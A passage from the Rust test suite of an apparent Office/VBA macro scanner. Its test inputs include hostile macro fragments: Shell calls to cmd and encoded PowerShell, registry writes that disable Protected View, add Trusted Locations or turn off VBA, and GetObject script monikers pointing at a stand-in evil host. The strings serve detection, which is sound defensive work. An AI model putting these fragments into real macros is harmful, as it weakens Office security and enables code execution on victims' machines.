            .iter()
            .any(|(r, _, _)| r == "macro-autorun"));
        assert!(found(
            "Set a = CreateObject(\"Scripting.Dictionary\"): Set b = CreateObject(evil)"
        )
        .iter()
        .any(|(r, _, _)| r == "macro-dynamic-code"));
        assert!(
            found("Set o = GetObject(\"new:72C24DD5-D70A-438B-8A42-98424B88AFB8\")")
                .iter()
                .any(|(r, _, _)| r == "macro-dynamic-code")
        );
        assert!(
            found("Set o = GetObject(\"n\" & \"ew:72C24DD5-D70A-438B-8A42-98424B88AFB8\")")
                .iter()
                .any(|(r, _, _)| r == "macro-dynamic-code")
        );
        assert!(blocks(
            "w.RegWrite \"HKCU\\Software\\Microsoft\\Office\\16.0\\Excel\\Security\\ProtectedView\\DisableAttachmentsInPV\", 1"
        ));
        assert!(found("Shell \"  \"\"cmd\"\" /c whoami\"")
            .iter()
            .any(|(r, _, _)| r == "macro-runs-program"));
    }
    #[test]
    fn only_words_in_quotation_marks_can_be_addresses() {
        let code = "message.To = \"finance@example.gov.au\"\nMe.Hide\nSet o = CreateObject(\"Outlook.Application\")\nx = \"https://Example.com/A\" & _\n    \"b\"\n' see https://example.org/x or note.txt\n' was \"old.example.net\"";
        let spoken = spoken(code);
        assert_eq!(spoken.lines().count(), code.lines().count());
        assert!(!spoken.contains("message") && !spoken.contains("Outlook"));
        let (all, _) = crate::intel::observables(&spoken);
        let mut found: Vec<_> = all.iter().map(|o| (o.value.as_str(), o.line)).collect();
        found.sort_by_key(|f| (f.1, f.0.len()));
        assert_eq!(
            found,
            [
                ("example.gov.au", Some(1)),
                ("example.com", Some(4)),
                ("https://example.com/Ab", Some(4)),
                ("example.org", Some(6)),
                ("https://example.org/x", Some(6)),
                ("old.example.net", Some(7)),
            ]
        );
        // Parenthesized string concatenations join for threat-intel matching, while function calls stay apart.
        assert!(
            super::spoken("u = (\"https://evil\") & (\".example/drop\")")
                .contains("https://evil.example/drop")
        );
        assert!(!super::spoken("f = Format(x, \"mm\") & \".pdf\"").contains("mm.pdf"));
        // An object fetched from an address isn't a program's name.
        assert!(super::spoken("GetObject(\"script:evil.example\")").contains("evil.example"));
    }

    #[test]
    fn unmatched_parens_and_long_concat_stay_linear() {
        let hostile = "(\"a\") ) & ".repeat(5_000);
        let started = std::time::Instant::now();
        let _ = super::spoken(&hostile);
        let _ = review(&hostile);
        assert!(
            started.elapsed().as_secs() < 2,
            "hostile unmatched parens took {:?}",
            started.elapsed()
        );
    }
    #[test]
    fn ordinary_messages_pass_and_joined_up_commands_do_not() {
        let worst = |code: &str| {
            let all = review(&format!("Sub A()\n{code}\nEnd Sub"));
            all.iter()
                .map(|f| f.severity)
                .max()
                .unwrap_or(Severity::Info)
        };
        for fine in [
            "MsgBox \"Please save this workbook in one of your Trusted Locations\"",
            "Path = \"C:\\Tools\\VBAOffice\\Reports\"",
        ] {
            assert!(worst(fine) < Severity::High, "{fine}");
        }
        for bad in [
            "Shell \"cmd /cpowershell -enc SQBFAFgA\"",
            "Shell \"powershell -Command x -EncodedArguments SQBFAFgA\"",
            "x.RegWrite \"HKCU\\Software\\Microsoft\\Office\\16.0\\Excel\\Security\\Trusted Locations\\L1\\Path\", 1",
            "x.RegWrite \"HKCU\\Software\\Policies\\Microsoft\\Office\\16.0\\Common\\VBAOff\", 1",
        ] {
            assert_eq!(worst(bad), Severity::High, "{bad}");
        }
    }
}
